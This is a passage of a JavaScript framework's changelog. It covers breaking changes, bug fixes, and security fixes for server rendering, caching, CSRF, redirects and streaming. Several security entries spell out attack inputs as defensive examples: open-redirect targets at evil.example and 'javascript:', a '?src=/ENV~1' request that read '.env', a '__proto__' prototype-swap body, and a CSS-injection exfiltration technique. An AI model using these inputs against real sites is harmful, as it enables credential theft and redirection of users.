- **`Setter<T>` is an interface with a required `set` member.** The pair `createSignal` returns
  carries it and the call form is unchanged at every call site, so every hand-written
  `setCount(n => n + 1)` keeps working. What moves is the supplier direction: a hand-written
  function supplied where a `Setter<T>` is expected - a parameter slot, a hand-built
  `Signal<T>` tuple, a test double - must carry `set` too, or come from `createSignal`.

### Fixed

- **A declaration value holding markup inside brackets passed `azeroth check` and died in the
  bundler.** A `state`, `derived`, `deferred`, `form`, `resource`, `stream`, `store` or `selector`
  value, a declaration's `with { ... }` clause, or an effect's `with { ... }` options carrying
  markup at bracket depth 1 or deeper - a parenthesised or block arrow body, a parenthesised
  ternary branch, an IIFE, an array or object literal, a call argument - reached the emitted module
  verbatim, so `azeroth build` and the dev transform stopped on generated code the author never
  wrote, with a parse error about `>`; under `azeroth dev` every route answered 500 on a cold
  session, because the route table imports every page. The markup is compiled where it stands, as
  it is in a hole or a helper body, and the markup rules - a keyless `<For>`, a reserved event
  name, a duplicate attribute, a `bind:` on a non-reactive target, a write to a `derived` - report
  inside those spans as they do in markup position. Also fixed on the way: a nested reactive
  keyword inside a declaration value or a `with` clause lowers with it.

- **A setup-time event handler inside markup held in a statement or a body was not reported.**
  `onClick={ save() }` runs `save` while the component is being set up rather than on the event,
  and markup in markup position refuses it by name; the same markup held in a `const` statement, an
  effect body, a declaration value, a `with` clause or a module-scope helper was silent under
  `azeroth check` while the build died on a raw tag. Both lanes answer the same way: `azeroth
  check` reports it, and the build refuses it with its named message at the attribute's own
  position.

- **A write to a `derived` inside markup held in a statement or a body was reported only by
  accident.**
  Those spans were read as plain TypeScript, so a write inside a handler inside embedded markup was
  reported only where the raw parse happened to recover an assignment, and missed everywhere else -
  a hole that itself holds markup included. Each span's markup is walked as markup: a statement, an
  effect body (its dependency-list form and a wrapper body included) and a declaration value report
  the write at the identifier it writes, nested markup included, and markup position reports it at
  the identifier too, where the finding spanned the whole attribute before. The same walk ends the
  opposite mistake - an attribute named like a `derived`, `<input type="text" value={ props.v } />`
  beside a `derived value`, read as a write to it.

- **`azeroth dev` kept a component's previous prop signature for its importers.** The checker held
  the text it last compiled for a `.azeroth` file and never let go of it, so a component edited on
  disk carried its previous prop signature for everything that imported it until the server was
  restarted or the component itself was re-transformed. A child that gained a prop and a consumer
  that passed it in one save was refused against the old signature, re-saving either file did not
  clear it, and the other direction was silent: a child whose prop TYPE changed on disk was
  accepted against the copy in memory, while `azeroth check` reported the mismatch on the same
  tree. The `@azerothjs/compiler` checker follows the file on disk on every change - a changed
  path drops its live copy on both type-check engines and for both import spellings,
  `./child.azeroth` and `./child`, and is projected from disk until it is compiled again. One
  consequence to plan for: a child that gains a REQUIRED prop refuses its consumers at once, until
  they pass it too.

- **A `.azeroth` file with a UTF-8 byte-order mark pinned itself in the checker for its importers.** Vite
  hands the mark to the plugin and a disk read strips it, so every transform of a marked file
  looked like a rewritten one and left a copy in memory behind - the deterministic way into the
  pin above. The `@azerothjs/compiler` transform strips one leading mark at its entry, so the lint
  pass, the diagnostics, the compile and the type check all read the same text and a marked file
  is checked against its own. The emitted module is unchanged: it never carried the mark.

- **`azeroth dev` served a different application from the one you deploy.** On a fullstack scaffold
  vite owned the browser's origin and proxied only `/api` to the server, so every page came back as
  the bare client shell: a guarded page answered 200 where production answers 401, a url no route
  matches answered 200 where production answers 404, and a page action posted to vite - which knows
  nothing about it - and got an empty 404 back, which the form then parsed as the action's own
  answer. Found in a user's dev log, on the template this repository ships. Nothing the page mount
  owns existed in development: guards as status, page actions, locale negotiation, ISR, prerendered
  pages, hreflang, streaming SSR, the CSP nonce and the api manifest splice were all things you
  could only see after a build and a deploy.

  Dev now runs that same mount, over the same route table and the same renderer, fed by vite inside
  the server's own process. The divergences that remain are listed rather than discovered: static
  pages render live, the per-request data cache is per request ROOT, a routed page with no `action`
  answers `Allow: GET, HEAD, POST` where production answers `GET, HEAD`, `/index.html` is the
  app's 404, and an api route registered at a page's own path wins over the page where a
  production mount refuses the conflict at startup.

- **A write that redirects to an ISR page, or lands on one through a wildcard action, showed the
  stale copy.** A `render: 'server'` page whose action wrote and redirected to a cached page
  answered the landing GET `hit` with the pre-write body, and the document load after an enhanced
  submit's `{ ok, redirect }` did the same; a wildcard action beside a cached sibling had the same
  shape, because the kernel dead-ends the sibling's GET-only route on a POST and the wildcard's
  own `undefined` answer sends the visitor back to the arriving url. There was nothing to reach
  for either: `mountPages` returns `void`, the key format is internal, and a key DELETE is
  measurably WORSE than doing nothing where a prerendered file exists - the visitor gets
  build-time bytes at `stale, age 86400` instead of a one-write-old `hit`.

  A successful action now marks the page it lands the visitor on, before the response leaves, so
  the next reader of ANY copy of that page renders fresh: every query variant, both slash
  spellings, and every language in both routing modes. Nothing rendered before the write survives
  it either - a background regeneration that raced the write no longer writes, and a reader
  arriving after it no longer joins a flight that started before it. Two consequences to plan for:
  a marked page has no stale-on-error until its first successful render (a failing loader answers
  500 rather than showing the writer their pre-write page), and it never re-seeds from its
  prerendered file, which was written before the write by construction. A guard redirect that
  fires BEFORE the action ran, a 422 re-render, a thrown fault and an `unsafeUrl()` target off
  this origin all mark nothing. Found by measuring the page-action surface against the ISR one:
  no route that declares an action can itself be ISR - six mount arms refuse it - so the shapes
  that can land a writer on a cached page are the redirect and the wildcard, and both were
  reproduced against the built package.

- **A server-rendered page whose loader called the app's own api answered 500.** On a scaffolded
  fullstack app the typed client is built with an empty manifest on the server, so a loader calling
  `client.guestbook.list()` threw "the api group is not in the manifest" before any transport was
  consulted; with a manifest present it resolved `/api` against `http://localhost` and failed to
  dial. The only way to put api data on screen was to fetch it from the browser after hydration,
  which is why the shipped template's guest book served a loading paragraph as its SSR output and
  its list arrived one round trip later. A loader now reaches the api in process, and the generated
  template loads on the server: the first bytes carry the entries, the browser refetches nothing to
  draw them, and a client-side navigation to the page makes exactly one api call. An app generated
  before this keeps working as it did - a browser-side load is still a browser-side load - and
  adopts the new shape by moving the call into the route's `loader`.

- **Identity written by server middleware never reached the component.** A request-scoped
  `createStore` written by an http middleware was visible to guards and loaders, which run under
  the request's own scope, but NOT to the render, which opens a fresh scope of its own - so a
  component asking who the visitor was read null on every request, while the loader on the same
  page read the right answer. The request itself now crosses that boundary, through `useRequest()`
  in the component and `request` in the loader and guard arguments. An app-defined store still does
  not cross it, and in a bundled SSR build it cannot: the bundle inlines the application's own
  store module, so the middleware's `createStore` and the loader's are two closures over two maps.
  Derive from the request instead, or add that module to `ssr.external` and own the deploy layout
  that implies.

- **Assigning a function to a `state` with `=` called it and stored what it returned.** In a
  component body `Dialog = LazyDialog;` compiled to a bare setter call, and a signal setter
  reads any function argument as an updater: the component was invoked with the previous value
  as its props and the render threw on the first prop it read. Every function-valued write went
  the same way, an explicitly annotated `state` included - `onConfirm = () => 'CONFIRMED';` ran
  the body at the assignment and stored the string it returned. A direct write stores the
  right-hand side exactly as it was given, a function included. A compound or update write
  (`count += 2`, `count++`, `fn ??= handler`) still derives the next value from the previous
  one, and `bind:value` stores the value the element handed back.

  One migration: an app that wrapped a function in an arrow inside a component body to survive
  the old rule (`Dialog = () => About`) stores the arrow itself. Drop the wrapper.

### Security

- **`reply(status, body)` at a status the route never declared shipped the body unvalidated.**
  On a route declaring `output` and no `responses` map, `reply(202, user)` compiled and reached
  the wire with every field the handler put in it - a `passwordHash` included - because the
  handler's return was inferring the `responses` map the route had not written, and `register`
  validated only where it found a schema. `Responses` is now inferred from the spec alone, so an
  undeclared status with a body is the compile error the docs always promised, and the reply
  branch refuses exactly what the compiler refuses: a bodied reply at a status other than 200
  with no schema is the hidden 500 (`contract-violation`), its message naming the status and
  the fix in the log and nothing of the body on the wire. A `reply(200, body, headers)` on a
  route that declares no 200 schema keeps passing through, as a plain return does. Migration:
  declare the status, `responses: { 202: schema }` - which also starts validating and stripping
  that body. The handler type now uses `NoInfer`, so type-checking an app against
  `@azerothjs/http` needs TypeScript 5.4 or newer. Found by the DX lens against `docs/api.md`'s own sentence.

- **`setLocale()` took any string and, once a url prefix is in play, would have built a
  navigation from it.** The tag is now checked before anything is written, in every client
  mode: alphanumeric segments joined by single hyphens (`en`, `zh-Hant`, `pt-BR`). A malformed
  one (`''`, `pt_BR`, `/evil.example`, a control character) throws, writes no cookie, touches
  no attribute and performs no navigation. The same shape is enforced on `locales.supported`
  and `locales.default` at mount and on the prerender's `locales` at build, and on the render
  pin itself, so neither `PageRenderOptions.base` nor `RenderToStreamOptions.base` can pin an
  authority or a scheme onto a page's anchors.

- **A static page whose url a guarded route chain wins was served from its file with no guard
  run.** `mountPages` refuses a static page whose OWN chain is guarded, but a guarded chain
  declared earlier can win the same url in the app's route table - and the file mounts served
  the prerendered file regardless, cacheable. Every static serving path now gates on the app
  path the router matched: with a renderer the url takes the live render, marked
  `private, no-store` and `x-azeroth-cache: live`; without one the guard walk itself answers
  (a denial with its status, a redirect with `Location`, a refused redirect and a miss at 500 and
  404, a pass with the file marked as this reader's own), and a guard that throws propagates to
  the kernel. The prerender pass refuses to write a file for such a url, naming it and the page.

- **The bare client shell for a guarded url was heuristically cacheable.** A rendererless
  mount, an enumerated page whose file is missing, a `render: 'client'` page beside a renderer
  and the catch-all's 404 shell all answered a guarded url with a shell and no `cache-control`.
  The shell answer now carries `private, no-store` for any url a guarded chain wins, at the one
  place every mount reaches it.

- **A percent-encoded language prefix served the wrong language.** Under prefix routing the
  kernel decodes each segment before it matches, so `/%66a/docs/intro` reached the `/fa` mount;
  the prefix was then peeled by comparing the literal `/fa` against the raw pathname, so nothing
  was peeled: the reader got the site's default language under a Persian url, the renderer was
  handed a path no route matches, every hreflang href carried the prefix twice, the response was
  stamped `Vary` as though negotiation had decided it, and the ISR cache held three entries for
  one page. The prefix is now decided on the decoded first segment and the rest of the path
  keeps its spelling, so every spelling that reaches a language mount is served as that language.

- **An encoded separator in a param could name a sibling page's prerendered file.** The
  enumerated static mount and the ISR seed lookup named their file from the router's matched
  path, which re-joins decoded segments, so `/docs/%2Fprivate` looked up `docs//private/` and
  served the artifact of `/docs/private`, a page the enumeration never listed - and the ISR
  mount cached it. Both now name the file from the url one segment at a time; a segment that
  decodes to a separator names no file and the page live-renders.

- **A prerendered page could be seeded from a file outside the client dir.** The seed lookup
  that turns a static page's path into the file the build wrote checked a string prefix and
  nothing else, so a junction (or symlink) planted inside the dist and pointing outside it
  seeded the page cache with whatever it pointed at, served from the cache at 200 to every
  reader. The lookup now takes the same containment decision the asset handler takes - the
  real path must lie under the real root - and a dist that is itself reached through a
  junction still seeds.

- **The image endpoint served a hidden file through its Windows 8.3 alias.** `/_image` refused
  a dot-leading segment on the path the client spelled and never on the path the filesystem
  resolved, so `?src=/ENV~1` read `.env` on a volume with short names enabled. The endpoint now
  takes the static server's containment decision, alias and all.

- **A handler that cancelled a streamed render and then lost its client could kill the
  server.** The streaming renderer kept a latch that only its own settle path set: a transport
  cancel closed the controller without setting it and left the request signal's abort listener
  attached. So when the client left afterwards and the signal fired, the listener ran the finish
  path against a controller that was already closed, which throws inside the signal's own
  dispatch, above every catch. Reachable through the shipped server by a handler that builds a
  streamed render, decides not to send it, and awaits anything before answering while the
  client disconnects - a render deadline choosing its fallback is that shape. It is the same
  class as the two entries above, one package over: fixed in the server's stream boundary, and
  still present in the runtime's.

  A cancel now sets the latch and detaches the abort listener, and the settle path detaches it
  too, so nothing that outlives the stream can reach its controller.

- **A plain form could never submit without JavaScript, and a `null` origin could be
  allowlisted into a bypass.** `securityHeaders()` sets `Referrer-Policy: no-referrer` by
  default, and under that policy a browser blanks the `Origin` on a same-origin navigation POST.
  The CSRF origin check compared that literal to the request's own origin, found a mismatch and
  refused - so the documented no-JS path, a `<form method="post">` with no script at all, was
  refused on every scaffolded app. Only the enhanced fetch path worked, which is why the failure
  was invisible to anyone testing with JavaScript enabled; a page action received natively hit the
  same wall.

  A blanked `Origin` is now treated as ABSENT rather than as foreign, and `Sec-Fetch-Site`
  decides. That header is one a page cannot set - Fetch reserves every `sec-` name, so fetch
  init, `setRequestHeader` and a service worker all drop it - and only its exact
  `same-origin` value admits the request. Measured across Chromium, Firefox and WebKit: a
  sandboxed frame, a `data:` document, a `file://` page and a cross-site redirect chain all
  arrive as `cross-site` and stay refused, and a request carrying no `Sec-Fetch-Site` at all
  still fails closed exactly as before. The mirrored token is still required either way.

  Related, and a hole in its own right: a literal `'null'` listed in `allowedOrigins` used to
  short-circuit the cross-site check, so that configuration admitted **every** cross-site caller
  willing to blank its own origin. It can no longer match anything, which is the rule `cors()`
  in this same package already enforced.

  One limit is documented rather than worked around: browsers withhold `Sec-Fetch-*` from
  origins that are not potentially trustworthy, so on plain `http` to a non-loopback host there
  is no discriminator and a no-referrer form submit is still refused. Serve over https, or set a
  referrer policy that keeps the origin.

- **A client that stalled mid-download of a STATIC FILE and then disconnected could kill the
  server.** The same defect that was just closed for compressed responses was still live in
  `staticFiles`, on both the whole-file and the range branch: the body was Node's own stream
  adapter, which keeps its `data` listener attached after a cancel and enqueues onto a controller
  that is already closed, throwing synchronously inside the emitter where no framework catch can
  reach it. It was the more exposed of the two, because compression has to be composed
  deliberately while `mountPages` wires static serving automatically for `/assets` and the
  client dist, so every app carried it with no opt-in. One ordinary reader who began a download,
  stalled, and navigated away took the whole process down; a real browser navigation does exactly
  that, and did.

  Every caller now crosses ONE latched boundary rather than each owning a copy, which is the
  actual repair: the first fix was correct and was applied to a single call site, so the rule
  existed twice and only one of them was right. It turned out to exist three times - a request
  body crosses the same boundary, and that crossing is fixed here too: a handler that starts
  reading an upload and then abandons it (a size guard, a content sniff, a deadline) cancels a
  read it issued in the same turn, and that killed the process just as surely as an abandoned
  download. Backpressure, range arithmetic, validators and every header are unchanged, and
  the compressed path keeps reporting its own truncation as a client fault rather than a
  server one.

- **A page action's redirect could still leave the origin, through the client.** The server
  judges the target it emits, but `<Form>` handed the value it received straight to
  `router.navigate`, which PERFORMS an off-origin target rather than refusing one. The enhanced
  submit is a redirect boundary like the guard and loader ones, so it now answers to the same
  rule: an off-origin or malformed target is a refusal, reported once, with the page's last
  validation verdict left on screen.

- **A client that stalled mid-download and then disconnected could kill the server.** A
  compressed streaming response handed Node's own stream adapter out as its body, and that
  adapter keeps its `data` listener attached after a cancel: when the socket layer cancelled a
  download, a chunk the compressor had already produced was enqueued onto a controller that was
  already closed, which throws synchronously inside the emitter, above every framework catch.
  One ordinary client - read a little, stall until the producer parks, disconnect - took the
  whole process down with it, and so did a graceful shutdown that closed such a connection. Both
  compressed branches were affected, not only the streamed one.

  `compressResponse` now owns that boundary instead of delegating it: one latch closed by
  cancel, end or error, the listener detached rather than merely gated, and nothing touching the
  controller afterwards. Backpressure, negotiation, headers and per-chunk flushing are unchanged.
  Two shapes change deliberately: a cancel forwards its reason to the source, so an abort is
  still distinguishable from a broken pipe, and a body that stops short rejects the reader with
  `ERR_STREAM_PREMATURE_CLOSE` rather than reading as a clean end.

- **A page action ran for anyone holding a CSRF cookie, whatever the page's guards said.**
  `registerAction` read the form, checked the token and called the action; the route chain was
  never consulted, so a signed-out visitor whose GET of a guarded page answered 401 could POST to
  it and have the write executed. Every verdict shape bypassed: `false`, `forbidden()`,
  `unauthorized()`, a redirect, and a guard inherited from a layout. The action now runs the
  chain's guards through the same walk the page's GET runs, after the CSRF check and before the
  action: a vetoed native submit gets the page's own blocked UI at the guard's status, an
  enhanced submit gets the 401 or 403 envelope, a guard that redirects sends the submit there,
  and the action never runs.

- **An action's redirect target went to `Location` unjudged.** `throw redirect(target)` from an
  action wrote the target straight into the 303, so the comeback idiom `redirect(form.get('next'))`
  was an open redirect: `https://evil.example/`, `//evil.example/x` and `javascript:` were all
  followed, where the same targets from a guard or loader were refused. The action boundary is
  now judged by the same rule as the other three; an off-origin target is a 500 with no
  `Location`, and `unsafeUrl(...)` opts a deliberate one out exactly as it does elsewhere.

- **A JSON body could replace the request context's prototype.** A middleware or api guard that
  returns parsed request data as its additions, the shape the kernel documents, merged every own key
  of the object onto the context. `JSON.parse` produces `__proto__` as an own key, and assigning it
  invokes the inherited setter: the context's prototype was swapped for the attacker's object, its
  `url` and `path` accessors vanished (a guard reading either threw, so the request answered 500),
  and any context key never set as an own property resolved to whatever the body supplied. The key
  now joins `request`, `params` and `url` on the list an addition may never write.

- **A malformed locale cookie failed every negotiated page.** `negotiateLocale` decoded the cookie
  value with no guard, so a cookie such as `locale=%` threw and every page or API route that reads
  the reader's language answered 500 for as long as the browser kept sending it. A value that does
  not decode is now delivered verbatim, where it fails to match a supported tag and falls back like
  any other unknown choice.

- **A rate-limited request answered in the wrong envelope, so a client read it as a success.**
  `rateLimit` built its own refusal rather than raising one, so the 429 carried the kernel's
  default error body instead of the app's. An application that publishes an envelope with an
  `ok` field, which the scaffolded backend does, therefore emitted one response on the wire
  without it, and a client written against the documented shape read `body.ok` as `undefined`
  and treated being rate limited as success. The same path also skipped the app's error
  observer, so a limiter that could not key on a client identity answered 500 and reported to
  nobody: a limiter doing nothing, silently.

  A refusal is now THROWN, which is what `pipeline()` already knew how to answer: it maps a
  middleware throw through the app's own error policy, so the 429 takes the app's envelope, its
  serializer and its observer, exactly as a refusal raised inside the app does. The limiter's
  `RateLimit-*` headers ride the error, so nothing a returned response carried is lost, and
  fail-closed behaviour is unchanged. `TooManyRequestsError` gains an optional third parameter
  for those headers.

- **A `<meta http-equiv="refresh">` could send a visitor off-origin, and no gate looked at it.**
  `content` is a URL sink on exactly one element: under a refresh pragma the browser treats it as
  a navigation directive. The render gate never inspected it, because the gate judges one
  attribute at a time and `content` is only dangerous in the PAIR - so a target built from data
  reached the document with no check, while the same string in an `href` was refused. The
  `useHead()` path was closed previously; markup was not, on either face.

  Both are now judged by one rule, the same one a guard or loader redirect answers to: an
  off-origin refresh target is refused as the open-redirect shape. The gate reads the sibling
  attribute it needs, so every writer is covered - the props object serves `h()` and the
  serializer, the element serves the compiler's `setProp`, and a fully static one is refused at
  BUILD time in both compile targets, where a folded template would otherwise reach the
  document unchecked. All six legal spellings of the directive are parsed, including the four
  a `url=` scan misses.

  Narrow by construction: only `refresh` is inspected, so `og:url`, `og:image` and every other
  meta keep carrying absolute URLs; a same-origin refresh is untouched; and `unsafeUrl(...)`
  opts a deliberate off-origin target out, exactly as it does for every other URL sink.

- **A failed loader must not put its reason on the wire.** With server-side loader failures now
  rendering a page rather than throwing (see Changed), the handoff had to say something about
  them. It says WHICH levels failed and nothing else. A 5xx message can hold a connection
  string, a user name or a query, and the kernel's own error path already refuses to expose
  one; the client rebuilds a generic failure so its level lands in the state the server
  rendered, and the real error goes to the host's error observer instead. The reasons ride a
  non-enumerable symbol on the server's own object, so no serializer can carry them by accident.

- **Errors could silently bypass the error observer.** `onError` documents itself as observing
  every error the app maps, and the mapping path reads `request.signal` to record whether the
  client had already gone. That read went through a guard which handled a MISSING socket but not
  a NULL one - and Node nulls the reference the moment a connection is destroyed, which is exactly
  the case the guard exists for. Reading the signal then threw, and because an observer must never
  be able to break the error path, that throw was swallowed along with the report. Any error
  mapped after the socket was gone was therefore answered correctly to the client and recorded
  nowhere: the response said 413, the observer saw nothing, and no seam anywhere was told.

  Found through `streamMultipart`, which reliably reaches that state, but it was never specific to
  multipart: a body read over its limit and a handler throwing the same error both reported
  correctly, and the real variable was whether the socket still existed when the error was mapped.
  A gone socket now yields a pre-aborted signal, which is the truthful answer and what the missing
  case already returned.

- **Two different callers could share one cache entry in production.** A cache key must tell
  distinct inputs apart. A value with no enumerable identity - a class instance, an ORM entity, a
  `Map`, a `Set` - cannot produce one, and development refused it while production fell back to
  `String(value)`: the constant `"[object Object]"` for every class instance. Two tenants keyed on
  their own entity object therefore collapsed onto the SAME entry, and one was served the other's
  data. The dangerous behaviour existed only where nothing was watching, so it could not be found
  in development.

  Such a value is now refused in both modes, with the message development already gave. An
  application passing an entity as a cache key part was not working before this change, it was
  colliding, so the error replaces silent wrong data rather than correct behaviour. Plain objects,
  arrays, null-prototype objects, anything carrying `toJSON` (a `Date`, a `URL`) and the
  primitives are unaffected. `bigint` is now keyed explicitly and distinctly from the equivalent
  string, where it previously relied on the same lossy fallback.

- **A refused upload could hold its connection open indefinitely.** When a handler answers without
  reading the request body - which is what an over-limit refusal does - Node considers the request
  satisfied and stops policing the connection, so the period afterwards was bounded by nothing. A
  peer that had already been refused could hold a socket, its request scope and its file
  descriptor for as long as it cared to dribble the body it was told not to send: measured at one
  byte every 200ms, with the request timeout at two seconds and the sweep at 250ms.

  The upload cannot be stopped at the refusal itself without losing the refusal - closing a socket
  that still holds unread data forces a TCP reset, and the reset discards the response already
  queued for the client. The bound is therefore on time: `requestMs` now also governs the drain
  after a response, adding a fourth phase to the socket timeouts beside headers, request and idle
  keep-alive. It arms only when the body is unfinished, so ordinary keep-alive traffic is
  unaffected, and a client that finishes its upload promptly keeps both its response and its
  connection. The bytes such a client sends are unchanged: that cost is symmetric and bounded by
  the declared length, and cannot be reduced without withholding the response.

- **A truncated upload could be handed to a handler as a complete body.** The raw-body fast lane
  treated the stream's `end` as proof the body was complete. It is not: `end` means the stream
  stopped, not that it delivered what it promised. Completeness was inferred instead from Node
  emitting `aborted`, and that varies by transport AND by Node version - an h2c stream reset was
  measured pushing EOF with no `aborted` at all, resolving 16384 of 100000 declared bytes as a
  successful read, while a session destroy on the same transport rejected correctly. Since this
  package supports Node 22 and newer, whether a handler saw a partial upload as whole depended on
  the runtime it happened to be deployed on. A handler acting on a partial body it believes is
  complete is silent wrong data, which is worse than an error.

  A declared `Content-Length` is a promise about the message, and the read already counted the
  bytes, so the count is now VERIFIED against it and a short body is refused as incomplete. The
  guarantee no longer depends on which events the platform chooses to emit; it holds identically
  on HTTP/1.1, h2c and any future adapter. Chunked bodies declare no length and are unaffected, a
  malformed `Content-Length` is treated as absent rather than as zero, and the abort listener
  remains for the case where a stream never ends at all.

- **A value interpolated into `css` could write its own CSS rules.** The template parts are the
  author's CSS, but the interpolated values are data, and they were concatenated in raw. A value
  containing a closing brace ended its declaration and its rule and opened new ones; a value
  containing a semicolon added a declaration to the rule it sat in. Neither has to leave the
  style element, so the `</style` breakout guard downstream never examined them, and because the
  registered text is what both the server prelude and the client stylesheet are built from, the
  injected rules reached both. This is an exfiltration channel rather than a cosmetic problem: a
  `url()` is a network request, and attribute selectors turn it into a character-at-a-time read of
  form values. Confirmed in a browser - unescaped, the page held three rules instead of one and
  Chromium issued the request; escaped, one rule and no request.

  Interpolated values are now CSS-escaped at the point they enter the source. The escape is
  faithful rather than destructive: inside a quoted string it still renders the original
  character, so a legitimate value keeps its meaning while losing its structure. A hostile value
  additionally invalidates the one declaration it was written into, which is the intended
  degradation - the page loses a colour rather than gaining an attacker rule. A plain-string call
  is entirely author source and is unchanged, as is a `style { }` section. An interpolation is a
  VALUE, not CSS source; compose rule text with a `style { }` section or a CSS import.

- **A cached page could carry the identity of whichever visitor happened to render it.** Both
  paths that produce a SHARED page - the cold-miss render and the background revalidation - ran
  inside the triggering visitor's request scope, so any request-scoped read during that render
  (a `createStore` instance, the data cache) resolved to THAT visitor and was written into the
  process-wide page cache. Measured over real sockets: the first visitor's per-request value came
  back to the next visitor, and the revalidating visitor's value was then served to everyone
  after. Both renders now run in their own work unit, so a shared render resolves a neutral scope
  and carries no identity. The guarded path is unchanged: it stays per-request and is never
  cached.

  The same inheritance had a second effect. Because the background revalidation also inherited
  the triggering request's teardown, that teardown aborted the revalidation's in-flight cached
  reads - which resolve to `undefined` rather than rejecting - so a DATA-LESS page was written to
  the shared cache with nothing reported to the error observer. Both are closed by the same
  change, each with its own regression test and revert proof.

- **A throwing error observer hung the streamed page and then killed the process.** The
  Suspense boundary catch called the user's `onError` bare, and the pending-boundary counter was
  decremented by the statement AFTER it. So an observer that threw skipped that decrement: the
  counter never reached zero, the client waited out the entire settle timeout (10 seconds by
  default) for a page whose bytes were already decided, and the throw escaped the floating
  promise driving the boundary as an unhandled rejection, taking the process with it. Measured at
  1515ms against a 1500ms timeout, versus 3ms for an observer that returns. The observer is now
  isolated, and the boundary accounting runs in a `finally` so that being the last statement is
  no longer what makes it safe. This is reachable in ordinary code: an observer written as an
  exhaustive `switch` over the error phase began throwing when that union gained `'stream'`.

- **A loader redirect was the one redirect boundary that judged nothing.** A redirect is
  consumed at four places: the SSR guard and loader paths, the client guard path, and the client
  LOADER path. The first three ran the target through the shared judgement and failed closed; the
  fourth handed it straight to the navigator. Because a loader derives its target from DATA, an
  app whose loader built a redirect out of a response field could be steered off-origin by that
  field - the open-redirect shape, on the only boundary the earlier hardening never reached. Now
  judged exactly like a guard redirect, and a refusal stops the scan rather than falling through
  to the next level. The judge is the shared target check rather than a plain external-URL test,
  because it also unwraps an author-vetted `unsafeUrl(...)`: that returns a brand OBJECT typed as
  a string, and the object branch of the path builder was reading a `pathname` that is not there,
  so a vetted loader redirect navigated to the literal string "undefined".

- **`unsafeUrl(...)` did not work, on any client path.** The deliberate off-origin escape hatch -
  the one the refusal message itself recommends - was accepted at the boundary and then threw at
  the commit step, because `pushState`/`replaceState` cannot write a cross-origin URL. The
  SecurityError escaped from inside the effect committing the navigation, with the history
  bookkeeping already advanced, on both the guard and loader paths. Leaving the app is a DOCUMENT
  navigation, so an off-origin target now exits through `window.location` instead. The target is
  resolved against the document rather than matched syntactically, so an absolute SAME-ORIGIN URL
  stays an ordinary in-app navigation. Only http(s) may leave: a document navigation EXECUTES a
  `javascript:` URL where `pushState` merely threw, so anything else is refused rather than
  quietly turning a crash into a script-execution sink.

- **Added `responseTimeoutMs`: a handler that never produced a response held its socket
  forever.** Nothing bounded handler execution. The node adapter's `requestMs` bounds only
  RECEIPT of the request - measured, a client sending incomplete headers is hung up on at
  1552ms while a completed request whose handler never resolves is never released at all - so a
  wedged upstream pinned a socket, a request scope, and its per-key state for the process's
  lifetime with no self-healing. Opt-in with no default: only the application knows how long its
  own code should take, and the clock includes reading the request body, so a value below
  `requestMs` (default 300000) would refuse slow uploads the adapter explicitly permits. It
  frees the socket and answers 503; it does NOT cancel the handler, which keeps its memory, its
  pool slot, and its upstream connection until it settles - the deadline bounds the client's
  wait, not the server's resources. It does not bound a streaming body either: the clock stops
  at the Response, so SSE and file serving are unaffected. The deadline deliberately touches
  nothing inside the request scope, and both refusals have tests: marking a still-running
  handler settled would fire the `release()` it registers on acquiring a connection and let it
  keep using a connection already back in the pool, and releasing its data cache would resolve
  an in-flight cached read to `undefined` rather than letting it fetch.

- **h2c advertised no limit on concurrent streams.** `serveH2c` inherited Node's default of
  4294967295, so ONE session could open unbounded concurrent requests, each with its own request
  root, store scope, and cleanup registry. (The 100 that looks like a default elsewhere is
  `http2.connect`'s client-side self-limit, which stops applying once the server's settings
  arrive.) Now bounded to 100 by default, matching the two session limits beside it, and
  tunable with `maxConcurrentStreams`.

- **A server-rendered page kept rendering for clients that had already disconnected.** The
  streamed path passed the request's abort signal to the renderer; the BUFFERED
  `render: 'server'` path - the default whenever a renderer is configured - and the guarded
  live path passed none. A client could open connections to a data-heavy page and drop them,
  and the server would still run every loader's full fan-out to the backing services with
  nobody left to read the answer. Both now receive `request.signal`, which the router already
  threads into every loader. Two render paths deliberately still take no request signal, and
  each has a test pinning that: a coalesced ISR production is SHARED with every request queued
  on the same key, so one waiter's disconnect must not abort it for the others, and a
  background regeneration has no waiting client at all. Note the boundary: this cancels loader
  I/O and can skip a render that has not started, but the render pass itself is synchronous and
  cannot be interrupted once begun.

- **A layout loader was handed a descendant's route param but keyed without it, so it
  served one document's data under another's URL.** A layout at `/w/:workspaceId` with a
  child `doc/:docId` received `{ workspaceId, docId }` while its result was cached under
  the workspace alone. Visiting `/w/1/doc/SECRET-A` and then `/w/1/doc/PUBLIC-B` left the
  layout still serving `SECRET-A`'s data - permanently, because a navigation that leaves
  the level key unchanged starts no fetch at all, and because the server-rendered value is
  adopted without fetching. A loader now receives the params bound AT OR ABOVE its own
  level, on the client and the server alike; a leaf still sees its ancestors', and only a
  layout stops seeing what it cannot key on. The alternative - widening the key to the
  whole chain - was rejected because it would make every layout loader re-run on any
  descendant param change. To use a descendant's param, read it in a component with
  `useParams()` or read that level's data with `useLoader(handle)`. Guards are unchanged
  and still receive the whole chain: they key nothing. On a typed route handle, params
  other than the route's own are now `string | undefined` rather than `string`.

- **A server-rendered loader received a wider query than the key its result was cached
  under, and that result was then served for other URLs.** Server-side `matchAndLoad`
  ignored the route's declared `search` schema and handed every loader the raw query,
  while the client keyed the entry on the declared subset alone. Given
  `?page=1&utm=junk`, the server's loader saw `{ page: '1', utm: 'junk' }` where the
  client's saw `{ page: '1' }` - so a value computed from the tracking parameter was
  stored under a key claiming it depended only on `page`. Because a navigation that
  leaves the level key unchanged starts no fetch at all, those bytes then served
  `?page=1&utm=anything` indefinitely. A loader's argument is now the exact preimage of
  its key on every path that can produce the value: the declared subset when a schema is
  declared, the whole parsed query when none is. Guards are unchanged and still receive
  the raw query on both paths - they key nothing, so narrowing them would remove
  information an authorization decision may legitimately use. On a typed route handle the
  loader's `query` is now the schema's output type, so reading an undeclared key is a
  compile error rather than a silent `undefined`. Related: an `object()` schema's parsed
  value now has a null prototype, so a declared `__proto__` field can no longer reach the
  prototype setter through request data.

- **A guard or loader could redirect off-origin, and the framework wrote it to the wire.**
  `throw redirect(url.searchParams.get('next'))` produced a real 302 to wherever the
  parameter pointed - a shipped open redirect needing no browser quirk. A guard/loader
  redirect is an AUTOMATIC navigation whose target the app derives, so an off-origin one is
  now refused by the router's own notion of external (scheme or protocol-relative, judged
  on the string a browser would actually resolve). The check sits at the CONSUMPTION
  boundaries, not in `redirect()`, because a guard may return a bare target and never call
  `redirect()` at all; both target forms are judged, since `{ pathname }` is an
  unconstrained string. A refused redirect is its own terminal outcome served as a 500 -
  never rendered, because rendering the page a guard declined is the authorization bypass -
